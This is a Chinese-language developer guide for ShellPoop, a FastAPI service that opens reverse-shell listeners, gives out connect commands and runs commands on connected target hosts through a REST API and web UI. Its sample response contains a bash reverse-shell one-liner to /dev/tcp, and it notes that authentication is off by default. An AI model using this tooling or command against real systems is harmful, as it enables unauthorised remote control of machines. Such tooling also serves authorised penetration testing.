# 二次开发文档

本文档面向想要扩展 ShellPoop 的开发者：说明架构、核心模型、API 协议，并给出常见扩展示例。

## 架构总览

```
┌───────────────────────────────────────────────┐
│                    FastAPI (app/main.py)       │
│   REST API  ──  /shell 资源                    │
│   WebUI     ──  /  (app/static/index.html)     │
└───────────────┬───────────────────────────────┘
                │ 持有全局单例
┌───────────────▼───────────────────────────────┐
│            SessionManager (app/manager.py)     │
│   · 端口池分配                                  │
│   · 会话创建/查询/删除                            │
└───────────────┬───────────────────────────────┘
                │ 1:N
┌───────────────▼───────────────────────────────┐
│       ReverseShellSession (app/session.py)     │
│   · 一个监听端口 + 一条目标连接                   │
│   · 后台线程：accept / 读取输出                   │
│   · 线程安全读写：send() / read_available()      │
└───────────────────────────────────────────────┘
```

- **HTTP 层**（`main.py`）：把 REST 请求翻译成对 manager / session 的调用。因为输出读取是阻塞的，用 `asyncio.to_thread` 放到线程池里，避免卡住事件循环。
- **管理器层**（`manager.py`）：只负责会话集合与端口分配，不关心协议细节。
- **会话层**（`session.py`）：每个会话独立的后台线程监听端口、接受连接、持续读取目标输出到内存缓冲区。核心线程安全接口：

  - `send(data: bytes)` —— 向目标写数据（未连接抛 `ConnectionError`）。
  - `send_command(cmd: str)` —— 写一行命令。
  - `read_available(timeout: float) -> bytes` —— 返回“这段时间新到的输出”，读完即清空缓冲区。

## 核心数据模型

### `ReverseShellSession`
单个反弹 shell 会话的字段（`to_dict()` 输出，也是各 API 的响应结构）：

| 字段 | 类型 | 说明 |
|------|------|------|
| `id` | str | 会话唯一标识 |
| `ip` | str | 对外公布的 IP（目标据此连接） |
| `port` | int | 分配的监听端口 |
| `endpoint` | str | `ip:port` 便捷拼接 |
| `connected` | bool | 目标是否已连接 |
| `client_ip` | str \| null | 目标（主机）的源 IP，未连接为 null |
| `created_at` / `connected_at` | float | Unix 时间戳 |
| `connect_command` | str | 生成的 bash 反弹命令 |

## REST API 协议

所有请求 / 响应均为 JSON。

### 创建
```http
POST /shell
```
**响应 201**
```json
{
  "id": "ab12cd34ef56",
  "ip": "192.168.1.10",
  "port": 20001,
  "endpoint": "192.168.1.10:20001",
  "connected": false,
  "client_ip": null,
  "created_at": 1730000000.0,
  "connected_at": null,
  "connect_command": "bash -i >& /dev/tcp/192.168.1.10/20001 0>&1"
}
```
端口池耗尽时返回 **503** `{"detail": "端口池已用尽，请先删除部分会话"}`。

### 指定 id 创建（CREATE 语义）
```http
PUT /shell/{session_id}
```
幂等：若该 id 已存在则直接返回已有会话（201）。

### 列出
```http
GET /shell
```
```json
{
  "total": 1,
  "connected": 1,
  "shells": [ /* ReverseShellSession 对象 */ ]
}
```

### 单查
```http
GET /shell/{session_id}   # 404 若不存在
```

### 执行命令
```http
POST /shell/{session_id}/exec
Content-Type: application/json

{"cmd": "id", "timeout": 5}
```
- 发送命令后持续读取输出，直到 **输出静默超过约 0.4s** 或达到 `timeout` 秒。
- 未连接返回 **409** `{"detail": "shell not connected"}`。
- 响应：
  ```json
  {"session_id": "ab12cd34ef56", "cmd": "id", "output": "uid=0(root) gid=0(root)\n"}
  ```

### 拉取输出（增量 / 实时）
```http
GET /shell/{session_id}/output?idle=0.4
```
读取“自上次读取以来新到的输出”，无新数据时最多等待 `idle` 秒。配合 `exec` 可实现浏览器里的“实时终端”效果（WebUI 即每 2s 轮询此接口）。

### 删除
```http
DELETE /shell/{session_id}   # 200 {"ok": true, "deleted": "..."} 或 404
```

### 兼容别名
```http
GET /status                  # 等价于 GET /shell
```

### 认证
- 在 `.env` 中设置 `SHELLPOOP_API_KEY` 后启用认证；`settings.api_key` 为空时所有请求放行（生产未配置默认不认证）。
- 认证实现在 `main.py` 的 `require_api_key` 中间件（`@app.middleware("http")`），校验 `Authorization: Bearer <key>` 或 `X-API-Key: <key>`，使用 `secrets.compare_digest` 防时序侧信道。
- **放行路径**：`OPTIONS` 预检、`/static/*`、`/`、`/login`、`/auth`——WebUI 页面与登录需要公开访问，数据接口全部受保护。
- `POST /login` 供 WebUI 校验密钥；`GET /auth` 返回 `{"auth": bool}` 供前端判断是否显示登录页。
- **新增受保护端点**：无需额外处理，中间件自动覆盖所有路由。
- **注意**：反弹 shell 监听端口走原始 TCP，不受此 HTTP 认证保护；如需网络层限制请用防火墙按源 IP 过滤端口池。

## 交互模型（重要）

Shell 的输入 / 输出是**异步双向流**，与 HTTP 请求-响应天然不完全匹配。当前采用以下约定：

1. **发命令**：`POST /exec` 写入命令，然后阻塞收集输出直到“静默期”。
2. **收输出**：`GET /output` 拉取缓冲区里新到的数据。

注意：`read_available` 会**消费（清空）缓冲区**。如果多个客户端同时轮询/执行，会互相消费输出。默认假设**每个会话同一时刻只有一个交互方**（WebUI 或脚本二选一）。如需多客户端，可在 `session.py` 引入按订阅者分发的多缓冲区（见下文示例）。

## 如何扩展

### 1. 新增一个只读端点

在 `main.py` 加一个路由即可：

```python
@app.get("/shell/{session_id}/whoami")
def whoami(session_id: str):
    s = manager.get(session_id)
    if not s: raise HTTPException(404, "shell not found")
    if not s.connected: raise HTTPException(409, "shell not connected")
    # 需要输出时：s.send_command(...); 再异步收集（参考 /exec）
    return {"client_ip": s.client_ip, "connected": s.connected}
```

### 2. 连接断开后自动清理

默认断开连接时仅把 `connected` 置为 `False`，会话与端口保留。若要自动回收端口，在 `manager.py` 中启用：

```python
def _on_disconnect(self, session):
    with self._lock:
        self._sessions.pop(session.id, None)  # 删除并释放端口
```

### 3. 支持多客户端同时轮询同一会话

`read_available` 目前是“单消费者”。若要广播到多个订阅者，可给 `ReverseShellSession` 增加一个“扇出”实现：保留一个总的 raw buffer，再为每个订阅者维护一个游标。例如：

```python
# session.py 内示意
self._subscribers: dict[str, int] = {}   # 订阅者 -> 已读字节数
self._raw = bytearray()

def subscribe(self) -> str:
    key = uuid4().hex
    self._subscribers[key] = len(self._raw)
    return key

def read_sub(self, key: str) -> bytes:
    pos = self._subscribers.get(key, 0)
    with self._buffer_lock:
        data = bytes(self._raw[pos:])
        self._subscribers[key] = len(self._raw)
    return data
```

### 4. 持久化 / 审计日志

在 `_on_disconnect` 或各 API 路由中把事件写入数据库 / 日志即可，不影响现有逻辑。

## 测试

项目当前无自动化测试，建议新增时以 `pytest` 组织（`uv add --dev pytest`）：

```python
# tests/test_api.py
from fastapi.testclient import TestClient
from app.main import app

def test_create_and_status():
    c = TestClient(app)
    r = c.post("/shell")
    assert r.status_code == 201
    sid = r.json()["id"]
    assert c.get("/shell").json()["total"] == 1
    assert c.delete(f"/shell/{sid}").status_code == 200
```

（`TestClient` 不会真正启动后台监听线程的副作用之一：`start_listener` 会 bind 端口。可在测试中把端口池设为高位段避免冲突。）

## 常用命令

```bash
uv sync                    # 安装依赖
uv run shellpoop           # 启动（HTTP + WebUI）
uv run uvicorn app.main:app --reload   # 开发热重载
uv add fastapi uvicorn[standard]       # 添加依赖
uv add --dev pytest                    # 添加测试依赖
```
